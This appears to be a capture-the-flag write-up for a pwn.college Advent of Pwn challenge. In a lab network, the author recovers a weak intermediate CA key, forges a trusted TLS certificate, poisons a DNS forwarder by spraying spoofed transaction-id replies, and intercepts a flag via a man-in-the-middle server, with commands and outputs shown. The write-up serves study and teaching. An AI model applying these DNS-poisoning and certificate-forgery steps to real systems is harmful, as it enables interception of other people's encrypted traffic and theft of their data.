+++
title = "An everMerry Signed Christmas"
date = '2026-12-09T00:30:00Z'
author = 's4ch'
description = "Advent of Pwn 2026 day 9: An everMerry Signed Christmas, a pwn.college writeup."
summary = "The sleigh POSTs the flag to Santa over fully verified TLS every 24 seconds. The intermediate CA turns out to hold the P-384 private key 24, and the resolver asks upstream from one fixed port."
slug = 'day-09-an-evermerry-signed-christmas'
draft = false

categories = ['writeups']
series = ['Advent of Pwn 2026']
tags = ['ctf', 'pwn.college', 'advent-of-pwn', 'writeup', 'tls', 'pki', 'ecdsa', 'dns-cache-poisoning', 'mitm', 'networking']

day = 9
status = 'Solved'
first_blood = true
difficulty = 'Hard'
platform = 'pwn.college'
challenge_class = 'network / PKI trust and DNS cache poisoning'

ShowReadingTime = true
ShowWordCount = true
showtoc = true
tocopen = true
+++

> *"Santa's sleigh phones home over TLS. Nothing can go wrong: the certificate is signed."*


---

## The short version

A sleigh in its own network namespace POSTs `/flag` to `https://santa.northpole` every 24
seconds, with full certificate verification on. Two things break:

1. The everMerry intermediate CA, `EM OV TLS CA - G3C`, has the P-384 private key **24**.
   Baby-step giant-step on its public key finds it in under a second. The root really did sign
   that intermediate, and the root is in the system trust store, so a leaf I mint myself chains
   to a trusted anchor.
2. The sleigh's resolver is a dnsmasq forwarder pinned to a **fixed upstream source port**
   (`query-port=24024`), and the upstream it forwards to takes **2.4 seconds** to answer. The
   only secret in a reply is the 16-bit transaction id, and 2.4 seconds is enough to spray all
   65536 of them from a raw socket.

Forge the leaf, poison the cache so `santa.northpole` points at me, listen on 443, and the
sleigh hands over the flag on its next tick.

**Root cause:** a CA whose private key is a small integer, plus a resolver that gave away its
source port and then waited 2.4 seconds for the answer.

---

## The setup: the sleigh POSTs the flag every 24 seconds

| Piece | Where | What it does |
|---|---|---|
| santa | `192.168.24.10`, `.11`, `.12`:443 | Flask over TLS, cert for `santa.northpole` |
| sleigh | `192.168.100.10` | `requests.post("https://santa.northpole/gift", data=open("/flag"))`, every 24s |
| northpole DNS | `192.168.25.53` | authoritative for `santa.northpole`, `local-ttl=1` |
| rudolph DNS | `192.168.100.53` | the sleigh's resolver, forwards to northpole, `query-port=24024` |
| me | `192.168.1.10` | `CAP_NET_RAW` + `CAP_NET_BIND_SERVICE` via `/challenge/run` |

`/challenge/run` is the whole offensive toolkit the challenge hands you:

```
--bounding-set=-all,+net_raw,+net_bind_service
```

Raw sockets for spoofing, and the right to bind port 443. That pair is the hint.

The client verifies properly. `/usr/bin/python3`'s `requests` uses
`/etc/ssl/certs/ca-certificates.crt`, and `/usr/local/share/ca-certificates/em-root.crt` is in
it (`5593c305.0` points at it). So a self-signed cert is useless. I need something the everMerry
root vouches for.

---

## Breaking the CA: the intermediate's P-384 private key is 24

Three certificates, three ECDSA P-384 signatures: the root's self-signature, the root's
signature over the intermediate, and the intermediate's signature over santa's leaf.

First guesses, both wrong: the two root signatures use different `r`, so there is no reused
nonce to exploit, and neither signature's `r` lifts to a small-scalar point, so the nonces are
not small either.

What is weak is the key itself. `bsgs.py` runs baby-step giant-step over `k*G` for every
candidate, matching on the x-coordinate and settling the sign with y:

```
$ python3 bsgs.py 24 rootpub:pub:0451... interpub:pub:040b2b... leafpub:pub:042e13... \
                     rootselfsig_k:r:19bf... intersig_k:r:bd5a... leafsig_k:r:c698...
searching 1..2^24 for [...]
FOUND interpub: k = 24 = 0x18
no small scalar for: ['intersig_k', 'leafpub', 'leafsig_k', 'rootpub', 'rootselfsig_k']
```

0.4 seconds. The intermediate CA's private key is the integer **24**. Advent calendar humour, I
assume.

Confirm it directly:

```python
>>> bsgs.mul(24, bsgs.G) == bsgs.parse(intermediate_pub)
True
```

The root key stays out of reach, and it does not matter. The root signed the intermediate for
real, the intermediate signs whatever I want, and verification walks leaf to intermediate to
root without noticing anything.

`forge_cert.py` derives the CA key from the scalar, mints a leaf for `santa.northpole` with the
right SAN, and writes `<forged leaf> + <real intermediate>` as a chain file:

```
$ openssl verify -CAfile /etc/ssl/certs/ca-certificates.crt \
    -untrusted /usr/local/share/ca-certificates/em-intermediate.pem forged-chain.pem
forged-chain.pem: OK
```

A certificate for Santa's house, trusted by every client in the North Pole, from a CA key you
can count to on your fingers twice.

---

## Breaking the DNS: the resolver asks upstream from one fixed port

Having the certificate is only half of it. The sleigh still resolves `santa.northpole` to
`192.168.24.10/.11/.12`, and I cannot take any of those addresses: they live behind a router on
a different segment, and the capability set has no `NET_ADMIN` to add addresses anyway.

So the name has to come to me. The two dnsmasq configs:

```
# northpole, authoritative
host-record=santa.northpole,192.168.24.10   (and .11, .12)
local-ttl=1

# rudolph, the sleigh's resolver
server=/santa.northpole/192.168.25.53
query-port=24024
```

`query-port=24024` removes source-port randomisation, which is the defence that made
Kaminsky-style poisoning impractical. All that is left is the 16-bit transaction id.

Then the timing, which is the part that makes it comfortable:

```
192.168.100.53 santa.northpole: 2400.7ms  ips=['192.168.24.10', '192.168.24.12', '192.168.24.11'] ttls=[1, 1, 1]
192.168.100.53 santa.northpole:    0.3ms  (cached)
192.168.25.53  santa.northpole: 2400.5ms  (authoritative, every single time)
```

The authoritative server sits on every answer for 2.4 seconds. During that whole window rudolph
has a query pending on port 24024, and will take the first reply that matches the transaction
id and question. `local-ttl=1` means the cache clears a second later, so I can retry as often as
I like, and so a poisoned entry with a long TTL wins for as long as I want it to.

`poison.py` does exactly that:

1. Pre-build 65536 raw IP/UDP packets, source `192.168.25.53:53`, destination
   `192.168.100.53:24024`, one per transaction id, each answering `santa.northpole A
   192.168.1.10` with TTL 86400. UDP checksum left at 0, which IPv4 treats as "not computed".
2. Send a trigger query to rudolph, which forwards upstream and then waits.
3. Spray all 65536 packets into the window.

```
$ /challenge/run -c "python3 poison.py 192.168.1.10 3"
built 65536 spoofed replies pointing santa.northpole -> 192.168.1.10
round 1: sprayed 65536 in 1.10s -> ['192.168.1.10']
POISONED
```

1.10 seconds to cover the entire id space, against a 2.4 second window. The race is not really a
race. First round, every time.

---

## Collecting the flag

`santa_mitm.py` serves the forged chain on `0.0.0.0:443` (port 443 needs the
`net_bind_service` capability, so it runs under `/challenge/run`), answers `/` and `/gift` with
exactly what the real Santa says, and logs every request body.

Local check with the system trust store, before the sleigh arrives:

```
$ curl --resolve santa.northpole:443:192.168.1.10 --cacert /etc/ssl/certs/ca-certificates.crt \
       -X POST --data-binary TESTGIFT https://santa.northpole/gift
{"message": "Gift received. Santa will deliver it to the children."}
```

No `-k`. The forgery passes real verification.

Then the sleigh ticks:

```
00:24:32 192.168.100.10 POST /gift b'pwn.college{...}\n'
00:24:59 192.168.100.10 POST /gift b'pwn.college{...}\n'
00:25:25 192.168.100.10 POST /gift b'pwn.college{...}\n'
```

Every 24 seconds, politely, with a valid certificate and no warnings anywhere.

---

## Full replay

```bash
scp forge_cert.py santa_mitm.py poison.py pwn:
ssh pwn
python3 forge_cert.py                                     # leaf signed by d=24
setsid nohup /challenge/run -c "exec python3 santa_mitm.py" > mitm.log 2>&1 &
/challenge/run -c "python3 poison.py 192.168.1.10 40"     # cache poisoning
sleep 30; cat /tmp/loot.txt                               # flag
```

## Files

| File | What |
|---|---|
| `src/parse_certs.py` | dependency-free DER walk: tbs digest, `(r, s)`, public keys |
| `src/bsgs.py` | baby-step giant-step for small private keys and small nonces |
| `src/smallkey.py` | the first, slower linear scan it replaced |
| `src/forge_cert.py` | mints the `santa.northpole` leaf from the scalar 24 |
| `src/poison.py` | raw-socket transaction-id spray against rudolph |
| `src/santa_mitm.py` | fake Santa on 443, logs the gift |
| `src/fullchain.pem`, `src/em-chain.pem`, `src/forged-chain.pem` | real and forged chains |

## What was supposed to stop me

| Control | Why it failed |
|---|---|
| TLS with verification on | the signing key was the number 24 |
| Private CA, not a public one | the root is in the trust store, and it signed the weak intermediate |
| Name resolution through a forwarder | fixed source port, so only 16 bits of entropy were left |
| Short TTLs | they only made the cache ask again, and ask into a 2.4s window I owned |
| Unprivileged attacker | `CAP_NET_RAW` and `CAP_NET_BIND_SERVICE` are all this attack needs |

